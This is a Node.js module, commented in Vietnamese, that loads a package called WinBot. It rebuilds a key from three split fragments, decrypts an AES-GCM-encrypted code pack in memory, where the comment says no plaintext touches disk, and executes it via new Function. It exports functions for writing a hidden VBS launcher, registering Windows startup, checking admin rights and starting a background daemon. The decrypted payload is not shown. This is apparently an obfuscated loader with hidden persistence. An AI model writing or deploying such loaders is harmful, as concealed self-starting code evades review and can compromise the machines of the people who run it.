/**
 * WinBot loader — giải mã gói WinBot đã mã hoá trong bộ nhớ rồi nạp module.
 * Không để lại bản rõ trên đĩa; cùng API export như bản gốc.
 */
import fs from 'node:fs';
import path from 'node:path';
import crypto from 'node:crypto';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { WB_PACK } from './winbot.pack.js';
import { WK1, WK2, WK3 } from './winbot.key.js';

const SELF = fileURLToPath(import.meta.url);
const LIB_DIR = path.dirname(SELF);

function deriveKey(saltBase64) {
  const a = Buffer.from(WK1, 'base64');
  const b = Buffer.from(WK2, 'base64');
  const c = Buffer.from(WK3, 'base64');
  const mixed = Buffer.alloc(a.length);
  for (let i = 0; i < a.length; i += 1) {
    mixed[i] = a[i] ^ b[i % b.length] ^ c[(i * 7 + 3) % c.length];
  }
  return crypto.createHash('sha256').update(mixed).update(Buffer.from(saltBase64, 'base64')).digest();
}

function decodePack() {
  try {
    const key = deriveKey(WB_PACK.s);
    const ciphertext = Buffer.concat(WB_PACK.o.map((index) => Buffer.from(String(WB_PACK.c[index] ?? ''), 'base64')));
    const decipher = crypto.createDecipheriv('aes-256-gcm', key, Buffer.from(WB_PACK.n, 'base64'));
    decipher.setAuthTag(Buffer.from(WB_PACK.t, 'base64'));
    return JSON.parse(Buffer.concat([decipher.update(ciphertext), decipher.final()]).toString('utf8'));
  } catch {
    throw new Error('Gói WinBot không hợp lệ hoặc đã bị sửa.');
  }
}

let cached = null;
function load() {
  if (cached) return cached;
  const data = decodePack();
  const module = { exports: {} };
  const requireFromLib = createRequire(SELF);
  const factory = new Function('require', 'module', 'exports', '__filename', '__dirname', '__PACKED_AGENT__', data.w);
  factory(requireFromLib, module, module.exports, path.join(LIB_DIR, 'winbot.js'), LIB_DIR, data.a);
  cached = module.exports;
  return cached;
}

export function isPortOpen(...args) { return load().isPortOpen(...args); }
export function isWindowsAdmin(...args) { return load().isWindowsAdmin(...args); }
export function detectWinBotPresence(...args) { return load().detectWinBotPresence(...args); }
export function writeHiddenLauncherVbs(...args) { return load().writeHiddenLauncherVbs(...args); }
export function registerWindowsStartup(...args) { return load().registerWindowsStartup(...args); }
export function ensureBridgeDaemon(...args) { return load().ensureBridgeDaemon(...args); }
export function startWindowsBot(...args) { return load().startWindowsBot(...args); }
